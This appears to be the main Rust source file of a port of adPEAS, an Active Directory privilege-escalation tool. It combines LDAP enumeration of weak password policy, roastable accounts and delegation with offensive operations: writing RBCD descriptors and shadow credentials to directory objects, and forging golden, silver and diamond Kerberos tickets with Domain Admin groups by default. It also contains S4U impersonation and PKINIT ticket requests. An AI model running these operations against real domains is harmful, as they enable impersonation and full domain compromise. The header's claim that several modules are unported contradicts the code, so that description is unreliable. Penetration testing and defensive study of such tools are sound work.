// adpeas.rs main.rs
//
// Rust port of adPEAS (61106960/adPEAS, PowerShell) - AD privilege-escalation
// enumeration. This port is a work in progress: the LDAP core plus the
// Domain, Accounts, Delegation and Computer check modules are implemented;
// ACL/DCSync, ADCS, GPO, Application and BloodHound modules are still to be
// ported (registry status: in_progress).
//
// FOR AUTHORIZED TESTING ONLY.

mod aes;
mod krb;
mod modules;
mod pac;
mod pkinit;
mod sd;
mod smb;

use anyhow::{anyhow, bail, Context, Result};
use bloodyad::ber;
use bloodyad::ldap::{Entry, LdapClient};
use bloodyad::sid;
use serde_json::json;

// ===================== findings =====================

#[derive(Debug, Clone)]
struct Finding {
    sev: &'static str, // CRIT, HIGH, MED, LOW, INFO
    module: &'static str,
    title: String,
    detail: String,
}

impl Finding {
    fn new(sev: &'static str, module: &'static str, title: impl Into<String>, detail: impl Into<String>) -> Self {
        Finding { sev, module, title: title.into(), detail: detail.into() }
    }
    fn color(&self) -> &'static str {
        match self.sev {
            "CRIT" => "\x1b[95m",
            "HIGH" => "\x1b[91m",
            "MED" => "\x1b[93m",
            "LOW" => "\x1b[94m",
            _ => "\x1b[90m",
        }
    }
    fn print(&self) {
        println!(
            "{}[{}]\x1b[0m \x1b[1m{}\x1b[0m ({}) - {}",
            self.color(),
            self.sev,
            self.title,
            self.module,
            self.detail
        );
    }
    fn to_json(&self) -> serde_json::Value {
        json!({"severity": self.sev, "module": self.module, "title": self.title, "detail": self.detail})
    }
}

// ===================== helpers =====================

fn entry_str(e: &Entry, key: &str) -> Option<String> {
    e.str_vals(key).into_iter().next()
}

fn entry_strs(e: &Entry, key: &str) -> Vec<String> {
    e.str_vals(key)
}

fn entry_u32(e: &Entry, key: &str) -> Option<u32> {
    let b = e.first_bytes(key)?;
    if b.len() >= 4 {
        Some(u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
    } else {
        None
    }
}

fn entry_u64(e: &Entry, key: &str) -> Option<u64> {
    let b = e.first_bytes(key)?;
    if b.len() >= 8 {
        Some(u64::from_le_bytes(b[..8].try_into().ok()?))
    } else {
        None
    }
}

fn entry_sid(e: &Entry, key: &str) -> Option<String> {
    let b = e.first_bytes(key)?;
    Some(sid::sid_to_string(b))
}

fn sid_rid(s: &str) -> Option<u32> {
    s.rsplit('-').next()?.parse().ok()
}

fn filetime_to_unix(ft: u64) -> i64 {
    if ft == 0 || ft >= 0x7fff_ffff_ffff_ffff {
        return 0;
    }
    (ft / 10_000_000) as i64 - 11_644_473_600
}

fn days_since(ft: u64) -> i64 {
    let unix = filetime_to_unix(ft);
    if unix == 0 {
        return -1;
    }
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    (now - unix) / 86400
}

fn uac(e: &Entry) -> u32 {
    entry_u32(e, "userAccountControl").unwrap_or(0)
}

fn dn_cn(dn: &str) -> String {
    dn.split(',').next().unwrap_or(dn).trim_start_matches("CN=").to_string()
}

// ===================== modules =====================

fn module_domain(c: &mut LdapClient, base: &str, out: &mut Vec<Finding>) -> Result<()> {
    let entries = c
        .search_scoped(base, 0, ber::filter_present("objectClass"), &[
            "objectSid", "ms-DS-Behavior-Version", "domainFunctionality", "forestFunctionality",
            "minPwdLength", "pwdHistoryLength", "pwdProperties", "lockoutThreshold",
            "maxPwdAge", "minPwdAge", "ms-DS-MachineAccountQuota", "machineAccountQuota",
            "trustDns", "distinguishedName",
        ])
        .context("domain object query failed")?;
    if let Some(d) = entries.first() {
        let name = entry_str(d, "distinguishedName").unwrap_or_else(|| base.to_string());
        if let Some(s) = entry_sid(d, "objectSid") {
            out.push(Finding::new("INFO", "Domain", format!("Domain {}", name), format!("objectSid {}", s)));
        }
        if let Some(v) = entry_u32(d, "domainFunctionality") {
            if v < 4 {
                out.push(Finding::new("MED", "Domain", "Old domain functional level", format!("level {} (< 2008 R2)", v)));
            }
        }
        if let Some(v) = entry_u32(d, "forestFunctionality") {
            if v < 4 {
                out.push(Finding::new("MED", "Domain", "Old forest functional level", format!("level {}", v)));
            }
        }
        if let Some(v) = entry_u32(d, "minPwdLength") {
            if v < 8 {
                out.push(Finding::new("HIGH", "Domain", "Weak minimum password length", format!("minPwdLength = {}", v)));
            }
        }
        if let Some(v) = entry_u32(d, "pwdHistoryLength") {
            if v < 5 {
                out.push(Finding::new("MED", "Domain", "Short password history", format!("pwdHistoryLength = {}", v)));
            }
        }
        if let Some(v) = entry_u32(d, "lockoutThreshold") {
            if v == 0 {
                out.push(Finding::new("HIGH", "Domain", "No account lockout", "lockoutThreshold = 0 (password spraying-friendly)"));
            } else if v > 10 {
                out.push(Finding::new("LOW", "Domain", "High lockout threshold", format!("lockoutThreshold = {}", v)));
            }
        }
        if let Some(v) = entry_u64(d, "maxPwdAge") {
            // 100ns units; 0 or max = never expires.
            if v == 0 || v == 0x8000_0000_0000_0000 {
                out.push(Finding::new("MED", "Domain", "Passwords never expire", "maxPwdAge = never"));
            } else {
                let days = (v as i64 / 10_000_000) / 86400;
                if days > 90 {
                    out.push(Finding::new("LOW", "Domain", "Long password maximum age", format!("{} days", days)));
                }
            }
        }
        if let Some(v) = entry_u32(d, "ms-DS-MachineAccountQuota").or_else(|| entry_u32(d, "machineAccountQuota")) {
            if v > 0 {
                out.push(Finding::new("HIGH", "Domain", "MachineAccountQuota > 0",
                    format!("every authenticated user can join {} computers (RBCD / resource-based attacks)", v)));
            }
        }
    }
    // Trusts.
    let trusts = c
        .search_scoped(base, 2, ber::filter_eq("objectClass", "trustedDomain"), &[
            "trustPartner", "trustDirection", "trustAttributes", "flatName", "trustType",
        ])
        .context("trust query failed")?;
    for t in &trusts {
        let partner = entry_str(t, "trustPartner").unwrap_or_default();
        let dir = entry_u32(t, "trustDirection").unwrap_or(0);
        let attrs = entry_u32(t, "trustAttributes").unwrap_or(0);
        let dir_s = match dir {
            1 => "inbound",
            2 => "outbound",
            3 => "bidirectional",
            _ => "disabled",
        };
        let mut notes = Vec::new();
        if attrs & 0x8 != 0 {
            notes.push("FOREST_TRANSITIVE");
        }
        if attrs & 0x20 != 0 {
            notes.push("WITHIN_FOREST");
        }
        if attrs & 0x400 != 0 {
            notes.push("CROSS_ORGANIZATION");
        }
        if attrs & 0x4 != 0 {
            notes.push("TREAT_AS_EXTERNAL");
        }
        out.push(Finding::new(
            if attrs & 0x4 != 0 { "HIGH" } else { "INFO" },
            "Domain",
            format!("Trust -> {}", partner),
            format!("direction {}, attributes 0x{:x} {}", dir_s, attrs, notes.join("|")),
        ));
    }
    Ok(())
}

const PRIV_GROUPS: &[(u32, &str)] = &[
    (512, "Domain Admins"),
    (518, "Schema Admins"),
    (519, "Enterprise Admins"),
    (520, "Group Policy Creator Owners"),
    (525, "Protected Users"),
    (526, "Key Admins"),
    (527, "Enterprise Key Admins"),
    (517, "Cert Publishers"),
];

fn module_accounts(c: &mut LdapClient, base: &str, out: &mut Vec<Finding>) -> Result<()> {
    let users = c
        .search_scoped(base, 2, ber::filter_eq("objectCategory", "person"), &[
            "sAMAccountName", "userAccountControl", "servicePrincipalName", "adminCount",
            "sIDHistory", "pwdLastSet", "lastLogonTimestamp", "description", "memberOf",
            "distinguishedName", "objectSid", "msDS-KeyCredentialLink", "primaryGroupID",
        ])
        .context("user query failed")?;
    let mut kerberoastable = 0;
    let mut asrep = 0;
    let mut admincount = 0;
    let mut sidhistory = 0;
    let mut never_expires = 0;
    let mut no_pwd = 0;
    let mut desc_creds = 0;
    let mut keycred = 0;
    for u in &users {
        let name = entry_str(u, "sAMAccountName").unwrap_or_else(|| dn_cn(&e_dn(u)));
        let flags = uac(u);
        if flags & 0x2 != 0 {
            continue; // disabled
        }
        let spns = entry_strs(u, "servicePrincipalName");
        if !spns.is_empty() && !spns.iter().any(|s| s.starts_with("krbtgt") || s.contains("kadmin")) {
            kerberoastable += 1;
            out.push(Finding::new("HIGH", "Creds", format!("Kerberoastable: {}", name), format!("SPN {}", spns.join(", "))));
        }
        if flags & 0x40_0000 != 0 {
            asrep += 1;
            out.push(Finding::new("HIGH", "Creds", format!("AS-REP roastable: {}", name), "DONT_REQ_PREAUTH without pre-authentication"));
        }
        if entry_u32(u, "adminCount") == Some(1) {
            admincount += 1;
        }
        if !entry_strs(u, "sIDHistory").is_empty() {
            sidhistory += 1;
            out.push(Finding::new("MED", "Accounts", format!("sIDHistory: {}", name), "history SID present (possible migration / privilege)"));
        }
        if flags & 0x1_0000 != 0 {
            never_expires += 1;
        }
        if entry_u64(u, "pwdLastSet") == Some(0) {
            no_pwd += 1;
            out.push(Finding::new("HIGH", "Accounts", format!("Must change password: {}", name), "pwdLastSet = 0"));
        }
        if let Some(d) = entry_str(u, "description") {
            let dl = d.to_lowercase();
            if dl.contains("pass") || dl.contains("pwd") || dl.contains("cred") {
                desc_creds += 1;
                out.push(Finding::new("MED", "Accounts", format!("Suspicious description: {}", name), format!("description: {}", d)));
            }
        }
        if !entry_strs(u, "msDS-KeyCredentialLink").is_empty() {
            keycred += 1;
            out.push(Finding::new("HIGH", "Accounts", format!("KeyCredentialLink: {}", name), "shadow credentials material present"));
        }
    }
    out.push(Finding::new("INFO", "Accounts", "User summary",
        format!("users {} | kerberoastable {} | asrep {} | adminCount {} | sidHistory {} | pwd-never-expires {} | must-change {}", users.len(), kerberoastable, asrep, admincount, sidhistory, never_expires, no_pwd)));
    let _ = keycred;
    let _ = desc_creds;

    // Privileged group membership.
    let groups = c
        .search_scoped(base, 2, ber::filter_eq("objectCategory", "group"), &["cn", "member", "objectSid", "adminCount"])
        .context("group query failed")?;
    for g in &groups {
        let gsid = entry_sid(g, "objectSid").unwrap_or_default();
        let rid = match sid_rid(&gsid) {
            Some(r) => r,
            None => continue,
        };
        if let Some((_, gname)) = PRIV_GROUPS.iter().find(|(r, _)| *r == rid) {
            let members = entry_strs(g, "member");
            out.push(Finding::new(
                if members.is_empty() { "INFO" } else { "INFO" },
                "Accounts",
                format!("Privileged group {} ({})", gname, gsid),
                format!("{} member(s)", members.len()),
            ));
            for m in members.iter().take(50) {
                out.push(Finding::new("INFO", "Accounts", format!("  member of {}: {}", gname, dn_cn(m)), m));
            }
        }
    }
    Ok(())
}

fn e_dn(e: &Entry) -> String {
    e.dn.clone()
}

fn module_delegation(c: &mut LdapClient, base: &str, out: &mut Vec<Finding>) -> Result<()> {
    let entries = c
        .search_scoped(base, 2, ber::filter_present("objectClass"), &[
            "sAMAccountName", "dNSHostName", "userAccountControl",
            "msDS-AllowedToDelegateTo", "msDS-AllowedToActOnBehalfOfOtherIdentity",
            "objectCategory", "distinguishedName",
        ])
        .context("delegation query failed")?;
    for e in &entries {
        let cat = entry_str(e, "objectCategory").unwrap_or_default().to_lowercase();
        if !cat.contains("user") && !cat.contains("computer") {
            continue;
        }
        let name = entry_str(e, "sAMAccountName")
            .or_else(|| entry_str(e, "dNSHostName"))
            .unwrap_or_else(|| dn_cn(&e.dn));
        let flags = uac(e);
        if flags & 0x8_0000 != 0 {
            out.push(Finding::new("HIGH", "Delegation", format!("Unconstrained delegation: {}", name), "TRUSTED_FOR_DELEGATION"));
        }
        let cdt = entry_strs(e, "msDS-AllowedToDelegateTo");
        if !cdt.is_empty() {
            let proto = flags & 0x100_0000 != 0;
            out.push(Finding::new(
                if proto { "HIGH" } else { "MED" },
                "Delegation",
                format!("Constrained delegation: {}", name),
                format!("-> {} {}(protocol transition {})", cdt.join(", "), if proto { "with " } else { "without " }, proto),
            ));
        }
        if let Some(b) = e.first_bytes("msDS-AllowedToActOnBehalfOfOtherIdentity") {
            if b.len() > 4 {
                out.push(Finding::new("HIGH", "Delegation", format!("RBCD configured: {}", name), "msDS-AllowedToActOnBehalfOfOtherIdentity present"));
            }
        }
    }
    Ok(())
}

fn module_computer(c: &mut LdapClient, base: &str, out: &mut Vec<Finding>) -> Result<()> {
    let comps = c
        .search_scoped(base, 2, ber::filter_eq("objectCategory", "computer"), &[
            "sAMAccountName", "dNSHostName", "operatingSystem", "operatingSystemVersion",
            "userAccountControl", "ms-Mcs-AdmPwd", "pwdLastSet", "lastLogonTimestamp",
        ])
        .context("computer query failed")?;
    let mut laps = 0;
    let mut old_os = 0;
    for e in &comps {
        let name = entry_str(e, "sAMAccountName").unwrap_or_else(|| dn_cn(&e.dn));
        let os = entry_str(e, "operatingSystem").unwrap_or_default();
        if !entry_strs(e, "ms-Mcs-AdmPwd").is_empty() {
            laps += 1;
        }
        let ol = os.to_lowercase();
        if ol.contains("xp") || ol.contains("2003") || ol.contains("vista") || ol.contains("2008")
            || ol.contains("windows 7") || ol.contains("windows 8") || ol.contains("2012")
        {
            old_os += 1;
            out.push(Finding::new("MED", "Computer", format!("Outdated OS: {}", name), os.clone()));
        }
        if let Some(ft) = entry_u64(e, "pwdLastSet") {
            let d = days_since(ft);
            if d > 90 {
                out.push(Finding::new("LOW", "Computer", format!("Old machine password: {}", name), format!("{} days", d)));
            }
        }
        let _ = entry_str(e, "dNSHostName");
    }
    out.push(Finding::new("INFO", "Computer", "Computer summary",
        format!("computers {} | LAPS {} | outdated OS {}", comps.len(), laps, old_os)));
    Ok(())
}

// ===================== CLI =====================

struct Args {
    host: String,
    port: u16,
    user: Option<String>,
    pass: Option<String>,
    base: Option<String>,
    modules: Vec<String>,
    out_json: Option<String>,
    no_color: bool,
    rbcd_write: Option<(String, String)>,
    shadow_write: Option<(String, String)>,
    forge_golden: Option<String>,
    forge_silver: Option<String>,
    forge_diamond: Option<String>,
    s4u2self: Option<String>,
    s4u2proxy: Option<String>,
    pkinit: Option<String>,
}

fn usage() -> ! {
    eprintln!(
        r#"adPEAS (Rust port, work in progress) - AD privilege escalation enumeration
Usage: adpeas -h <ldap_host[:port]> -u <user> -p <password> [-d <basedn>] [-m Domain,Accounts,Delegation,Computer] [-o report.json]

Implemented modules: Domain, Accounts, Creds, Rights, Delegation, ADCS, GPO,
Application, Computer, Shares (opt-in, SMB signing probe), Roast (opt-in,
AS-REP/Kerberoast against the KDC), Bloodhound (opt-in, ZIP export)
Ops: --rbcd-write <computerDN> <base64 SD> | --shadow-write <userDN> <base64 KeyCredentialLink>
Forge (offline): --forge-golden user:rid:realm:domainSID:krbtgtHex:out.kirbi[:groups[:etype]]
                 --forge-silver user|rid|realm|domainSID|svcHex|spn|out.kirbi[|groups[|etype]]
                 --forge-diamond in.kirbi:krbtgtHex:out.kirbi[:groupsToAdd[:etype]]
                 etype: 23=RC4-HMAC (default), 17=AES128, 18=AES256
S4U (needs KDC via -h): --s4u2self realm:user:pass:impersonate:serviceAccount:out.kirbi
                        --s4u2proxy realm|user|pass|impersonate|targetSPN|evidence.kirbi|out.kirbi[|rbcd]
PKINIT: --pkinit cert.der|key.pem|out.kirbi|user|realm   (KDC via -h; key = PKCS#8 PEM/DER)
Diff:  adpeas diff <baseline.json> <current.json>
Authorized testing only."#
    );
    std::process::exit(1);
}

fn parse_args(argv: &[String]) -> Result<Args> {
    let mut a = Args {
        host: String::new(),
        port: 389,
        user: None,
        pass: None,
        base: None,
        modules: vec![
            "Domain".into(),
            "Accounts".into(),
            "Creds".into(),
            "Rights".into(),
            "Delegation".into(),
            "ADCS".into(),
            "GPO".into(),
            "Application".into(),
            "Computer".into(),
        ],
        out_json: None,
        no_color: false,
        rbcd_write: None,
        shadow_write: None,
        forge_golden: None,
        forge_silver: None,
        forge_diamond: None,
        s4u2self: None,
        s4u2proxy: None,
        pkinit: None,
    };
    let mut i = 1;
    let mut need = |i: &mut usize| -> Result<String> {
        *i += 1;
        argv.get(*i).cloned().ok_or_else(|| anyhow!("missing value"))
    };
    while i < argv.len() {
        match argv[i].as_str() {
            "-h" => {
                let v = need(&mut i)?;
                match v.rsplit_once(':') {
                    Some((h, p)) if p.parse::<u16>().is_ok() => {
                        a.host = h.to_string();
                        a.port = p.parse()?;
                    }
                    _ => a.host = v,
                }
            }
            "-u" => a.user = Some(need(&mut i)?),
            "-p" => a.pass = Some(need(&mut i)?),
            "-d" | "-b" => a.base = Some(need(&mut i)?),
            "-m" => a.modules = need(&mut i)?.split(',').map(|s| s.trim().to_string()).collect(),
            "-o" => a.out_json = Some(need(&mut i)?),
            "-nc" => a.no_color = true,
            "--rbcd-write" => {
                let dn = need(&mut i)?;
                let v = need(&mut i)?;
                a.rbcd_write = Some((dn, v));
            }
            "--shadow-write" => {
                let dn = need(&mut i)?;
                let v = need(&mut i)?;
                a.shadow_write = Some((dn, v));
            }
            "--forge-golden" => a.forge_golden = Some(need(&mut i)?),
            "--forge-silver" => a.forge_silver = Some(need(&mut i)?),
            "--forge-diamond" => a.forge_diamond = Some(need(&mut i)?),
            "--s4u2self" => a.s4u2self = Some(need(&mut i)?),
            "--s4u2proxy" => a.s4u2proxy = Some(need(&mut i)?),
            "--pkinit" => a.pkinit = Some(need(&mut i)?),
            "-?" | "--help" => usage(),
            other => bail!("unknown option '{}'", other),
        }
        i += 1;
    }
    if a.host.is_empty()
        && a.forge_golden.is_none()
        && a.forge_silver.is_none()
        && a.forge_diamond.is_none()
        && a.s4u2self.is_none()
        && a.s4u2proxy.is_none()
        && a.pkinit.is_none()
    {
        usage();
    }
    Ok(a)
}

fn run() -> Result<()> {
    let argv: Vec<String> = std::env::args().collect();
    if argv.get(1).map(|s| s.as_str()) == Some("diff") {
        return run_diff(&argv);
    }
    let args = parse_args(&argv)?;
    if args.forge_golden.is_some()
        || args.forge_silver.is_some()
        || args.forge_diamond.is_some()
        || args.s4u2self.is_some()
        || args.s4u2proxy.is_some()
        || args.pkinit.is_some()
    {
        return run_forge(&args);
    }
    let mut c = LdapClient::connect(&args.host, args.port)
        .with_context(|| format!("cannot connect to {}:{}", args.host, args.port))?;
    match (&args.user, &args.pass) {
        (Some(u), Some(p)) => c.bind_simple(u, p).context("bind failed")?,
        _ => c.bind_simple("", "").context("anonymous bind failed")?,
    }

    // ---- offensive LDAP writes (explicit opt-in flags) ----
    {
        use base64::Engine as _;
        if let Some((dn, b64)) = &args.rbcd_write {
            let v = base64::engine::general_purpose::STANDARD
                .decode(b64.as_bytes())
                .map_err(|_| anyhow!("--rbcd-write value is not valid base64"))?;
            // LDAP modify op 2 = replace.
            let rc = c
                .modify(dn, 2, "msDS-AllowedToActOnBehalfOfOtherIdentity", &[v])
                .context("RBCD write failed")?;
            println!("[+] RBCD security descriptor written to {} (LDAP result {})", dn, rc);
            return Ok(());
        }
        if let Some((dn, b64)) = &args.shadow_write {
            let v = base64::engine::general_purpose::STANDARD
                .decode(b64.as_bytes())
                .map_err(|_| anyhow!("--shadow-write value is not valid base64"))?;
            // LDAP modify op 0 = add.
            let rc = c
                .modify(dn, 0, "msDS-KeyCredentialLink", &[v])
                .context("shadow credential write failed")?;
            println!("[+] KeyCredentialLink added to {} (LDAP result {})", dn, rc);
            return Ok(());
        }
    }

    // base: -d or rootDSE defaultNamingContext/namingContexts
    let base = match &args.base {
        Some(b) => b.clone(),
        None => {
            let dse = c
                .search_scoped("", 0, ber::filter_present("objectClass"), &["defaultNamingContext", "namingContexts"])
                .context("rootDSE query failed")?;
            let e = dse.first().ok_or_else(|| anyhow!("empty rootDSE"))?;
            entry_str(e, "defaultNamingContext")
                .or_else(|| entry_strs(e, "namingContexts").into_iter().next())
                .ok_or_else(|| anyhow!("no naming context; pass -d"))?
        }
    };

    println!("adPEAS (Rust port) - base {} on {}:{}", base, args.host, args.port);
    let mut findings: Vec<Finding> = Vec::new();
    for m in &args.modules {
        let r = match m.to_lowercase().as_str() {
            "domain" => module_domain(&mut c, &base, &mut findings),
            "accounts" => {
                module_accounts(&mut c, &base, &mut findings)?;
                modules::module_accounts_extras(&mut c, &base, &mut findings)
            }
            "creds" => modules::module_creds_extras(&mut c, &base, &mut findings),
            "rights" => modules::module_rights(&mut c, &base, &mut findings),
            "delegation" => module_delegation(&mut c, &base, &mut findings),
            "adcs" => modules::module_adcs(&mut c, &base, &mut findings),
            "gpo" => {
                modules::module_gpo(&mut c, &base, &mut findings)?;
                match modules::module_gpo_content(
                    &mut c,
                    &base,
                    &args.host,
                    args.user.as_deref(),
                    args.pass.as_deref(),
                    &mut findings,
                ) {
                    Ok(()) => Ok(()),
                    Err(e) => {
                        findings.push(Finding::new("INFO", "GPO", "GPO content scan unavailable", format!("{:#}", e)));
                        Ok(())
                    }
                }
            }
            "application" => modules::module_application(&mut c, &base, &mut findings),
            "computer" | "computers" => {
                module_computer(&mut c, &base, &mut findings)?;
                modules::module_computer_extras(&mut c, &base, &mut findings)
            }
            "shares" => modules::module_shares(&mut c, &base, &args.host, args.user.as_deref(), args.pass.as_deref(), &mut findings),
            "roast" => modules::module_roast(&mut c, &base, &args.host, args.user.as_deref(), args.pass.as_deref(), &mut findings),
            "bloodhound" => modules::module_bloodhound(&mut c, &base, ".", &mut findings),
            other => Err(anyhow!("module '{}' is not ported yet", other)),
        };
        if let Err(e) = r {
            findings.push(Finding::new("INFO", "Error", format!("module {} failed", m), format!("{:#}", e)));
        }
    }

    for f in &findings {
        if args.no_color {
            println!("[{}] {} ({}) - {}", f.sev, f.title, f.module, f.detail);
        } else {
            f.print();
        }
    }
    let counts = |sev: &str| findings.iter().filter(|f| f.sev == sev).count();
    println!(
        "\nSummary: CRIT {} | HIGH {} | MED {} | LOW {} | INFO {}",
        counts("CRIT"), counts("HIGH"), counts("MED"), counts("LOW"), counts("INFO")
    );
    if let Some(path) = &args.out_json {
        let arr: Vec<_> = findings.iter().map(|f| f.to_json()).collect();
        let doc = json!({"tool": "adpeas-rust", "base": base, "findings": arr});
        std::fs::write(path, serde_json::to_vec_pretty(&doc)?)
            .with_context(|| format!("cannot write {}", path))?;
        println!("[+] JSON report written to {}", path);
        // Companion text + HTML reports next to the JSON (like upstream).
        let stem = path.rsplit_once('.').map(|(s, _)| s).unwrap_or(path.as_str());
        let mut txt = String::new();
        for f in &findings {
            txt.push_str(&format!("[{}] {} ({}) - {}\n", f.sev, f.title, f.module, f.detail));
        }
        let txt_path = format!("{}.txt", stem);
        std::fs::write(&txt_path, &txt).with_context(|| format!("cannot write {}", txt_path))?;
        let html_path = format!("{}.html", stem);
        std::fs::write(&html_path, render_html(&base, &findings))
            .with_context(|| format!("cannot write {}", html_path))?;
        println!("[+] text report written to {}", txt_path);
        println!("[+] HTML report written to {}", html_path);
    }
    Ok(())
}

fn hex_key(s: &str, etype: i64) -> Result<Vec<u8>> {
    let want = if etype == 18 { 64 } else { 32 };
    if s.len() != want {
        bail!("key for etype {} must be {} hex chars, got {}", etype, want, s.len());
    }
    let mut out = Vec::with_capacity(want / 2);
    let b = s.as_bytes();
    for i in (0..want).step_by(2) {
        let hi = char::from(b[i]).to_digit(16).ok_or_else(|| anyhow!("invalid hex"))?;
        let lo = char::from(b[i + 1]).to_digit(16).ok_or_else(|| anyhow!("invalid hex"))?;
        out.push(((hi << 4) | lo) as u8);
    }
    Ok(out)
}

fn hex_bytes(s: &str) -> Result<Vec<u8>> {
    if s.len() % 2 != 0 {
        bail!("odd hex length");
    }
    let mut out = Vec::with_capacity(s.len() / 2);
    let b = s.as_bytes();
    for i in (0..s.len()).step_by(2) {
        let hi = char::from(b[i]).to_digit(16).ok_or_else(|| anyhow!("invalid hex"))?;
        let lo = char::from(b[i + 1]).to_digit(16).ok_or_else(|| anyhow!("invalid hex"))?;
        out.push(((hi << 4) | lo) as u8);
    }
    Ok(out)
}

/// Pop a trailing etype field ("17"/"18"/"23") if present.
fn pop_etype(fields: &mut Vec<&str>) -> i64 {
    if let Some(last) = fields.last() {
        if matches!(*last, "17" | "18" | "23") && fields.len() > 1 {
            let e: i64 = last.parse().unwrap();
            fields.pop();
            return e;
        }
    }
    23
}

fn parse_groups(s: Option<&str>, default: &[u32]) -> Vec<u32> {
    match s {
        Some(v) if !v.trim().is_empty() => v
            .split(',')
            .filter_map(|x| x.trim().parse::<u32>().ok())
            .collect(),
        _ => default.to_vec(),
    }
}

fn run_forge(args: &Args) -> Result<()> {
    if let Some(spec) = &args.pkinit {
        let f: Vec<&str> = spec.split('|').collect();
        if f.len() < 5 {
            bail!("--pkinit expects cert.der|key.pem|out.kirbi|user|realm (KDC via -h)");
        }
        if args.host.is_empty() {
            bail!("--pkinit needs -h <kdc host>");
        }
        let (cert_file, key_file, out, user, realm) = (f[0], f[1], f[2], f[3], f[4]);
        let cert_der = std::fs::read(cert_file).with_context(|| format!("cannot read {}", cert_file))?;
        let key_bytes = std::fs::read(key_file).with_context(|| format!("cannot read {}", key_file))?;
        let res = pkinit::pkinit_auth(&args.host, user, realm, &cert_der, &key_bytes)?;
        std::fs::write(out, &res.kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] PKINIT TGT for {} written to {} ({} bytes, session etype {})", user, out, res.kirbi.len(), res.session_etype);
        return Ok(());
    }
    if let Some(spec) = &args.s4u2self {
        let f: Vec<&str> = spec.split(':').collect();
        if f.len() < 6 {
            bail!("--s4u2self expects realm:user:pass:impersonate:serviceAccount:out.kirbi (KDC via -h)");
        }
        if args.host.is_empty() {
            bail!("--s4u2self needs -h <kdc host>");
        }
        let (realm, user, pass, impersonate, svc, out) = (f[0], f[1], f[2], f[3], f[4], f[5]);
        let tgt = krb::get_tgt(&args.host, user, realm, pass).context("TGT acquisition failed")?;
        let kirbi = krb::s4u2self(&args.host, &tgt, user, realm, impersonate, svc)?;
        std::fs::write(out, &kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] S4U2Self ticket for {} written to {} ({} bytes)", impersonate, out, kirbi.len());
        return Ok(());
    }
    if let Some(spec) = &args.s4u2proxy {
        let f: Vec<&str> = spec.split('|').collect();
        if f.len() < 7 {
            bail!("--s4u2proxy expects realm|user|pass|impersonate|targetSPN|evidenceFile|out.kirbi[|rbcd]");
        }
        if args.host.is_empty() {
            bail!("--s4u2proxy needs -h <kdc host>");
        }
        let (realm, user, pass, impersonate, spn, evidence_file, out) = (f[0], f[1], f[2], f[3], f[4], f[5], f[6]);
        let rbcd = f.get(7).map(|v| v.eq_ignore_ascii_case("rbcd")).unwrap_or(false);
        let ev_data = std::fs::read(evidence_file).with_context(|| format!("cannot read {}", evidence_file))?;
        let evidence = krb::ticket_from_kirbi(&ev_data)?;
        let tgt = krb::get_tgt(&args.host, user, realm, pass).context("TGT acquisition failed")?;
        let kirbi = krb::s4u2proxy(&args.host, &tgt, user, realm, impersonate, spn, &evidence, rbcd)?;
        std::fs::write(out, &kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] S4U2Proxy ticket for {} -> {} written to {} ({} bytes)", impersonate, spn, out, kirbi.len());
        return Ok(());
    }
    if let Some(spec) = &args.forge_golden {
        let mut f: Vec<&str> = spec.split(':').collect();
        let etype = pop_etype(&mut f);
        if f.len() < 6 {
            bail!("--forge-golden expects user:rid:realm:domainSID:krbtgtHex:out.kirbi[:groups[:etype]]");
        }
        let (user, rid, realm, sid, hex, out) = (f[0], f[1].parse::<u32>()?, f[2], f[3], f[4], f[5]);
        let groups = parse_groups(f.get(6).copied(), &[512, 513, 518, 519, 520]);
        let key = hex_key(hex, etype)?;
        let kirbi = krb::forge_golden(user, realm, sid, rid, &groups, &key, etype, 2, 3650)?;
        std::fs::write(out, &kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] Golden Ticket for {} written to {} ({} bytes)", user, out, kirbi.len());
        return Ok(());
    }
    if let Some(spec) = &args.forge_silver {
        let mut f: Vec<&str> = spec.split('|').collect();
        let etype = pop_etype(&mut f);
        if f.len() < 7 {
            bail!("--forge-silver expects user|rid|realm|domainSID|svcHex|spn|out.kirbi[|groups[|etype]]");
        }
        let (user, rid, realm, sid, hex, spn, out) = (
            f[0],
            f[1].parse::<u32>()?,
            f[2],
            f[3],
            f[4],
            f[5],
            f[6],
        );
        let groups = parse_groups(f.get(7).copied(), &[513]);
        let key = hex_key(hex, etype)?;
        let kirbi = krb::forge_silver(user, realm, sid, rid, &groups, &key, etype, spn, 2, 3650)?;
        std::fs::write(out, &kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] Silver Ticket for {} ({}) written to {} ({} bytes)", user, spn, out, kirbi.len());
        return Ok(());
    }
    if let Some(spec) = &args.forge_diamond {
        let mut f: Vec<&str> = spec.split(':').collect();
        let _etype_hint = pop_etype(&mut f);
        if f.len() < 3 {
            bail!("--forge-diamond expects in.kirbi:krbtgtHex:out.kirbi[:groupsToAdd[:etype]]");
        }
        let (inp, hex, out) = (f[0], f[1], f[2]);
        let add = parse_groups(f.get(3).copied(), &[512]);
        let key = hex_bytes(hex)?;
        let data = std::fs::read(inp).with_context(|| format!("cannot read {}", inp))?;
        let kirbi = krb::forge_diamond(&data, &key, &add)?;
        std::fs::write(out, &kirbi).with_context(|| format!("cannot write {}", out))?;
        println!("[+] Diamond Ticket written to {} ({} bytes)", out, kirbi.len());
        Ok(())
    } else {
        Ok(())
    }
}

fn run_diff(argv: &[String]) -> Result<()> {
    if argv.len() < 4 {
        bail!("usage: adpeas diff <baseline.json> <current.json>");
    }
    let load = |p: &str| -> Result<Vec<serde_json::Value>> {
        let txt = std::fs::read_to_string(p).with_context(|| format!("cannot read {}", p))?;
        let doc: serde_json::Value = serde_json::from_str(&txt).with_context(|| format!("{} is not adPEAS JSON", p))?;
        let arr = doc
            .get("findings")
            .and_then(|v| v.as_array())
            .ok_or_else(|| anyhow!("{} has no findings array", p))?;
        Ok(arr.clone())
    };
    let key = |f: &serde_json::Value| -> String {
        format!(
            "{}|{}|{}|{}",
            f.get("severity").and_then(|v| v.as_str()).unwrap_or(""),
            f.get("module").and_then(|v| v.as_str()).unwrap_or(""),
            f.get("title").and_then(|v| v.as_str()).unwrap_or(""),
            f.get("detail").and_then(|v| v.as_str()).unwrap_or("")
        )
    };
    let base = load(&argv[2])?;
